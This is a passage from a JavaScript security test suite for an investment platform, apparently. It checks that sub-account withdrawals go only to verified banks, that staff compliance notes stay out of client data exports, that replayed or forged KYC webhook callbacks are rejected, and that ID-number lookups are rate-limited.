    await db.query(`UPDATE sub_accounts SET wallet_balance = 500, kyc_status = 'approved', sa_bank_name = 'Capitec', sa_bank_number = '1500777', sa_bank_status = 'pending' WHERE id = 'RF-SA-1'`);
    const lastSaWd = async () => one(`SELECT description FROM transactions WHERE sub_account_id = 'RF-SA-1' AND type = 'withdrawal' ORDER BY created_at DESC LIMIT 1`);
    r = await call('POST', '/api/withdrawals/request', T.vic, { amount: 100, sub_account_id: 'RF-SA-1', bank_name: 'Some Other Bank', bank_account_number: '99998888' });
    ok('a sub-account is the same: not until its own bank account is verified', r.status === 403 && /verified/i.test(r.body.error || '') && (await saBal()) === 500 && !(await lastSaWd()), `HTTP ${r.status} ${JSON.stringify(r.body)}`);
    await db.query(`UPDATE sub_accounts SET sa_bank_status = 'approved' WHERE id = 'RF-SA-1'`);
    r = await call('POST', '/api/withdrawals/request', T.vic, { amount: 100, sub_account_id: 'RF-SA-1', bank_name: 'Some Other Bank', bank_account_number: '99998888' });
    wd = await lastSaWd();
    ok('  and then to that account', r.status === 200 && (await saBal()) === 400 && !!wd && /Capitec/.test(wd.description) && /1500777/.test(wd.description) && !/Some Other Bank|99998888/.test(wd.description),
       `HTTP ${r.status} ${JSON.stringify(r.body)} ${JSON.stringify(wd)}`);

    /* ═══ 10. The client's own download ═════════════════════════════ */
    section('what staff write about a client is not in the client\'s download');
    await db.query(`INSERT INTO investor_notes (investor_id, admin_email, note) VALUES ($1, 'compliance.officer@rf.example.test', 'Flagged: possible structuring. Do not tip off.')`, [ATK]);
    r = await call('GET', '/api/privacy/export', T.atk);
    const dump = JSON.stringify(r.body);
    ok('a client downloads their own records', r.status === 200 && r.body.investor && r.body.investor.id === ATK && Array.isArray(r.body.transactions) && Array.isArray(r.body.kyc_documents), `HTTP ${r.status} ${dump.slice(0, 160)}`);
    ok('  without the staff\'s notes about them, or who wrote them', !('investor_notes' in r.body) && !/structuring|tip off|compliance\.officer/i.test(dump), dump.slice(0, 200));

    /* ═══ 11. A callback that cannot be played back ═════════════════ */
    section('a verification callback is acted on once, when fresh, for a check we started');
    const smileSig = ts => crypto.createHmac('sha256', process.env.SMILE_API_KEY).update(ts + process.env.SMILE_PARTNER_ID).digest('base64');
    const smile = (investorId, ts, sig) => call('POST', '/api/fica/webhook/smile', null,
      { timestamp: ts, signature: sig === undefined ? smileSig(ts) : sig, PartnerParams: { user_id: investorId }, ResultCode: '0810', ResultText: 'Verified' });
    const kyc = async id => (await one('SELECT kyc_status FROM investors WHERE id = $1', [id])).kyc_status;
    const iso = ms => new Date(Date.now() + ms).toISOString();
    await db.query(`UPDATE investors SET kyc_status = 'pending', fica_auto_status = NULL WHERE id = ANY($1)`, [[ATK, VIC]]);
    await db.query(`UPDATE fica_checks SET check_date = NOW() WHERE id = 'RF-FC1'`);

    r = await smile(VIC, iso(0)); await settle(400);
    ok('a signed callback naming a client we started no check for changes nothing', r.status === 200 && (await kyc(VIC)) === 'pending', `HTTP ${r.status}, kyc ${await kyc(VIC)}`);
    r = await smile(ATK, iso(-2 * 3600 * 1000)); await settle(400);
    ok('nor one signed two hours ago', (await kyc(ATK)) === 'pending', `kyc ${await kyc(ATK)}`);
    r = await smile(ATK, iso(3600 * 1000)); await settle(400);
    ok('nor one dated an hour from now', (await kyc(ATK)) === 'pending');
    r = await smile(ATK, iso(0), 'not-the-signature'); await settle(400);
    const rNoTs = await smile(ATK, 'yesterday-ish'); await settle(400);
    ok('nor one that is not signed, or carries no readable time', (await kyc(ATK)) === 'pending' && rNoTs.status === 200);
    const tsGood = iso(-30 * 1000);
    r = await smile(ATK, tsGood); await settle(500);
    ok('a fresh one, for a client with a check of ours waiting, is acted on', (await kyc(ATK)) === 'verified', `kyc ${await kyc(ATK)}`);
    ok('  and recorded', (await db.query(`SELECT 1 FROM audit_events WHERE event_type = 'fica.smile_callback'`)).rowCount === 1);
    await db.query(`UPDATE investors SET kyc_status = 'pending' WHERE id = $1`, [ATK]);
    r = await smile(ATK, tsGood); await settle(500);
    ok('the very same callback sent again does nothing', (await kyc(ATK)) === 'pending' && (await db.query(`SELECT 1 FROM audit_events WHERE event_type = 'fica.smile_callback'`)).rowCount === 1, `kyc ${await kyc(ATK)}`);
    await db.query(`INSERT INTO fica_checks (id, investor_id, trigger, overall_status) VALUES ('RF-FC2', $1, 'signup', 'pending')`, [VIC]);
    r = await smile(VIC, tsGood); await settle(500);
    ok('  nor does it work with another client\'s name put in it', (await kyc(VIC)) === 'pending', `kyc ${await kyc(VIC)}`);
    await db.query(`UPDATE investors SET kyc_status = 'approved' WHERE id = ANY($1)`, [[ATK, VIC]]);

    /* ═══ 12. The ID-number question ════════════════════════════════ */
    section('"is this ID number a client?" is answered a few times, not a few thousand');
    const idSeen = {};
    for (let i = 0; i < 30; i++) { const x = await call('GET', '/api/auth/check-id?id_number=9001015009087', null); idSeen[x.status] = (idSeen[x.status] || 0) + 1; }
    const idOver = await call('GET', '/api/auth/check-id?id_number=9001015009087', null);
    ok('thirty an hour from one connection, and then no more', idSeen[200] === 30 && idOver.status === 429, `${JSON.stringify(idSeen)} then ${idOver.status}`);

    loud();
  } catch (err) {
    Object.assign(console, quiet);
    fail++;
    console.log(`  ✗ the check itself failed: ${err.stack || err.message}`);
  } finally {
    if (srv) await new Promise(r => srv.close(r));
    await db.end().catch(() => {});
  }
  console.log(`\n  ${pass} passed, ${fail} failed`);
  process.exit(fail ? 1 : 0);
})();
